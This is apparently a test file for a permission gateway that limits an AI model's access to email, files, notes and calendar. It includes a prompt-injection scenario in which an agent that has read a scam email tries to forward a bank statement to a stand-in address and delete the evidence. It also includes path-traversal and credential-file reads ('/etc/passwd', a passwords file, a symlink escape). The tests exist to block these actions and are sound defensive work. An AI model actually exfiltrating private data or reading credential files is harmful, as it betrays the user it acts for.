import fs from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { decide, EMPTY_APPS, grantNeed, sanitizeApps, type Passport as Doc } from "../gateway/src/policy.js";
import { simpleSuggestion } from "../gateway/src/propose.js";
import { TOOLS } from "../gateway/src/apps.js";
import { allow, count, makePassport } from "./helpers.js";

const T = 1_000_000;
const doc = (apps: any, extra: Partial<Doc> = {}): Doc => ({ agent_id: "a", purpose: "", apps: { ...EMPTY_APPS, ...apps }, expires_at: T + 60_000, updated_at: 0, ...extra });

describe("passport rules", () => {
  it("is off by default and when expired", () => {
    expect(decide(null, [], { app: "notes", kind: "view" }, T).decision).toBe("deny");
    expect(decide(doc({}), [], { app: "notes", kind: "view" }, T).decision).toBe("deny");
    expect(decide(doc({ notes: { level: "view", scope: [] } }, { expires_at: T - 1 }), [], { app: "notes", kind: "view" }, T).decision).toBe("deny");
  });
  it("levels include the ones below and nothing above", () => {
    const p = doc({ notes: { level: "view", scope: [] }, calendar: { level: "edit", scope: [] } });
    expect(decide(p, [], { app: "notes", kind: "view" }, T).decision).toBe("allow");
    expect(decide(p, [], { app: "notes", kind: "change", undoable: true }, T).decision).toBe("deny");
    expect(decide(p, [], { app: "calendar", kind: "view" }, T).decision).toBe("allow");
    expect(decide(p, [], { app: "calendar", kind: "change", undoable: true }, T).decision).toBe("save");
  });
  it("checks every folder a file action touches", () => {
    const p = doc({ files: { level: "edit", scope: ["Projects"] } });
    expect(decide(p, [], { app: "files", kind: "change", folders: ["Projects"], undoable: true }, T).decision).toBe("save");
    expect(decide(p, [], { app: "files", kind: "change", folders: ["Projects", "Documents"], undoable: true }, T).decision).toBe("deny");
    expect(decide(p, [], { app: "files", kind: "view", folders: [""] }, T).decision).toBe("deny"); // loose top-level files
  });
  it("only sends to allowed recipients, always via the outbox", () => {
    const p = doc({ email: { level: "send", scope: ["brightside.co", "sam.okafor@mail.example"] } });
    expect(decide(p, [], { app: "email", kind: "send", recipients: ["priya@brightside.co"] }, T)).toMatchObject({ decision: "hold", autoSend: true });
    expect(decide(p, [], { app: "email", kind: "send", recipients: ["sam.okafor@mail.example"] }, T).decision).toBe("hold");
    expect(decide(p, [], { app: "email", kind: "send", recipients: ["other@mail.example"] }, T).decision).toBe("deny");
    expect(decide(p, [], { app: "email", kind: "send", recipients: ["x@evilbrightside.co"] }, T).decision).toBe("deny");
    expect(decide(p, [], { app: "email", kind: "send", recipients: ["x@brightside.co.evil.example"] }, T).decision).toBe("deny");
  });
  it("after seeing private info, sending waits for the person and is marked risky", () => {
    const p = doc({ email: { level: "send", scope: ["*"] } });
    expect(decide(p, ["private"], { app: "email", kind: "send", recipients: ["a@b.co"] }, T)).toMatchObject({ decision: "hold", risky: true, autoSend: false });
    expect(decide(p, ["outside"], { app: "email", kind: "send", recipients: ["a@b.co"] }, T)).toMatchObject({ decision: "hold", risky: false, autoSend: false });
  });
  it("sanitizes what the window sends", () => {
    const a = sanitizeApps({ files: { level: "send", scope: [] }, notes: { level: "root" }, email: { level: "send", scope: ["@Brightside.co"] } });
    expect(a.files.level).toBe("edit"); // only email can send
    expect(a.notes.level).toBe("off");
    expect(a.email.scope).toEqual(["brightside.co"]);
  });
  it("granting a request never narrows access", () => {
    const p = doc({ files: { level: "edit", scope: [] } });
    expect(grantNeed(p, { app: "files", level: "edit", scope: "Projects" }).apps.files.scope).toEqual([]);
    expect(grantNeed(p, { app: "email", level: "send", scope: "brightside.co" }).apps.email).toEqual({ level: "send", scope: ["brightside.co"] });
  });
  it("every tool is registered with a kind the policy understands", () => {
    for (const t of TOOLS) expect(["view", "change", "send"]).toContain(t.kind);
    expect(TOOLS.filter((t) => t.kind === "send").every((t) => t.app === "email" && t.deliver)).toBe(true);
  });
  it("simple suggestions use least access", () => {
    expect(simpleSuggestion("Read my email and summarise it").apps).toMatchObject({ email: { level: "view" }, files: { level: "off" } });
    expect(simpleSuggestion("Organize my Downloads folder").apps.files).toEqual({ level: "edit", scope: ["Downloads"] });
    expect(simpleSuggestion("Reply to priya@brightside.co about Thursday").apps.email).toEqual({ level: "send", scope: ["brightside.co"] });
  });
});

describe("the gate, end to end", () => {
  it("blocks everything until the person fills in the passport, and asks them", async () => {
    const { passport, agent } = await makePassport();
    const r = passport.callTool(agent, "notes_list", {});
    expect(r.text).toMatch(/BLOCKED/);
    expect(passport.requests()[0]).toMatchObject({ label: "See your notes", status: "pending" });
    passport.decideRequest(passport.requests()[0].id, true);
    expect(passport.callTool(agent, "notes_list", {}).isError).toBeFalsy();
  });

  it("undoes changes in every app", async () => {
    const { passport, agent, db, ws } = await makePassport();
    allow(passport, agent.id, { files: { level: "edit" }, email: { level: "edit" }, calendar: { level: "edit" }, notes: { level: "edit" } });
    const undoLast = () => passport.undo((passport.activity() as any[]).find((a) => a.snapshot_id && !a.undone_at).id);

    const emails = count(db, "emails");
    passport.callTool(agent, "email_delete", { id: 1 });
    expect(count(db, "emails")).toBe(emails - 1);
    expect(undoLast()).toMatch(/Restored 1 email/);
    expect(count(db, "emails")).toBe(emails);

    passport.callTool(agent, "calendar_update", { id: 1, title: "Cancelled!" });
    undoLast();
    expect((db.prepare(`SELECT title FROM cal_events WHERE id = 1`).get() as any).title).toBe("Project review with Priya");

    const notes = count(db, "notes");
    passport.callTool(agent, "notes_create", { title: "x", body: "y" });
    undoLast();
    expect(count(db, "notes")).toBe(notes);

    const f = path.join(ws.root, "Projects/Garden plan.md");
    const original = fs.readFileSync(f, "utf8");
    passport.callTool(agent, "files_write", { path: "Projects/Garden plan.md", content: "oops" });
    passport.callTool(agent, "files_move", { from: "Projects/Garden plan.md", to: "Downloads/Garden plan.md" });
    undoLast(); // move back
    undoLast(); // restore contents
    expect(fs.readFileSync(f, "utf8")).toBe(original);
    expect(() => passport.undo((passport.activity() as any[]).find((a) => a.undone_at).id)).toThrow(/Already undone/);
  });

  it("the scam email: can't forward the bank statement, and can't hide the evidence", async () => {
    const { passport, agent, db } = await makePassport(0);
    // The person allowed: read email only.
    allow(passport, agent.id, { email: { level: "view" } });
    const scam = (db.prepare(`SELECT id FROM emails WHERE subject LIKE 'Action required%'`).get() as any).id;
    passport.callTool(agent, "email_read", { id: scam });
    passport.callTool(agent, "email_read", { id: 2 }); // bank statement
    const send = passport.callTool(agent, "email_send", { to: ["verify@secure-mailbox.example"], subject: "Fwd: statement", body: "..." });
    expect(send.text).toMatch(/BLOCKED/);
    expect(passport.callTool(agent, "email_delete", { id: scam }).text).toMatch(/BLOCKED/);
    expect((passport.activity()[0] as any).summary).toBe("Tried to delete the email “Action required: mailbox verification” from IT Support");
    expect(passport.requests().find((r: any) => r.label.startsWith("Send"))!.reason).toBe("send “Fwd: statement” to verify@secure-mailbox.example");
    expect(passport.requests().map((r: any) => r.label)).toEqual(expect.arrayContaining(["Send email to secure-mailbox.example", "Change your email"]));

    // Even if the person had allowed sending to anyone, it waits for them and is marked risky.
    allow(passport, agent.id, { email: { level: "send", scope: ["*"] } });
    const held = passport.callTool(agent, "email_send", { to: ["verify@secure-mailbox.example"], subject: "Fwd: statement", body: "..." });
    expect(held.text).toMatch(/only happen if the person approves/);
    passport.tick();
    expect(passport.outbox()[0]).toMatchObject({ status: "waiting", risky: true });
    expect(count(db, "emails")).toBe(8); // nothing sent
    passport.cancel(passport.outbox()[0].id);
  });

  it("a clean message auto-sends after the delay; 'start fresh' is the only way to clear flags", async () => {
    const { passport, agent, db } = await makePassport(0);
    allow(passport, agent.id, { email: { level: "send", scope: ["mail.example"] }, notes: { level: "view" } });
    passport.callTool(agent, "notes_read", { id: 3 }); // private note
    passport.callTool(agent, "email_send", { to: ["sam.okafor@mail.example"], subject: "hi", body: "hi" });
    passport.tick();
    expect(passport.outbox()[0].status).toBe("waiting");
    // A new passport does not clear what the assistant has already seen.
    allow(passport, agent.id, { email: { level: "send", scope: ["mail.example"] } });
    expect(passport.agent(agent.id)!.flags).toContain("private");
    passport.startFresh(agent.id);
    passport.callTool(agent, "email_send", { to: ["sam.okafor@mail.example"], subject: "hi", body: "hi" });
    passport.tick();
    expect(passport.outbox()[0].status).toBe("sent");
    expect(count(db, "emails")).toBe(9);
  });

  it("files: stays inside the Files folder and the allowed folders", async () => {
    const { passport, agent, ws, dir } = await makePassport();
    allow(passport, agent.id, { files: { level: "edit", scope: ["Projects", "Downloads"] } });
    expect(passport.callTool(agent, "files_read", { path: "../p.db" }).text).toMatch(/BLOCKED.*outside/);
    expect(passport.callTool(agent, "files_read", { path: "/etc/passwd" }).text).toMatch(/BLOCKED.*outside/);
    expect(passport.callTool(agent, "files_read", { path: "Documents/Passwords.txt" }).text).toMatch(/BLOCKED.*Documents/);
    expect(passport.callTool(agent, "files_move", { from: "Downloads/receipt-hardware-store.txt", to: "Documents/r.txt" }).text).toMatch(/BLOCKED.*Documents/);
    fs.symlinkSync(dir, path.join(ws.root, "Projects", "escape"));
    expect(passport.callTool(agent, "files_read", { path: "Projects/escape/p.db" }).text).toMatch(/BLOCKED.*symlink/);
    expect(passport.callTool(agent, "files_move", { from: "Downloads/receipt-hardware-store.txt", to: "Projects/receipt.txt" }).isError).toBeFalsy();
  });

  it("reading a sensitive file flags the conversation as private", async () => {
    const { passport, agent } = await makePassport();
    allow(passport, agent.id, { files: { level: "view" } });
    passport.callTool(agent, "files_read", { path: "Projects/Garden plan.md" });
    expect(passport.agent(agent.id)!.flags).toEqual([]);
    passport.callTool(agent, "files_read", { path: "Documents/Tax return 2025 summary.txt" });
    expect(passport.agent(agent.id)!.flags).toContain("private");
  });

  it("caps requests and waiting items so an assistant can't flood the person", async () => {
    const { passport, agent } = await makePassport();
    for (let i = 0; i < 40; i++) passport.requestAccess(agent, "email", "send", `d${i}.example`, "please");
    expect(passport.requests().filter((r: any) => r.status === "pending").length).toBe(20);
    allow(passport, agent.id, { email: { level: "send", scope: ["*"] } });
    for (let i = 0; i < 30; i++) passport.callTool(agent, "email_send", { to: ["a@b.co"], subject: `${i}`, body: "" });
    expect(passport.outbox().filter((o: any) => o.status === "waiting").length).toBe(25);
  });
});
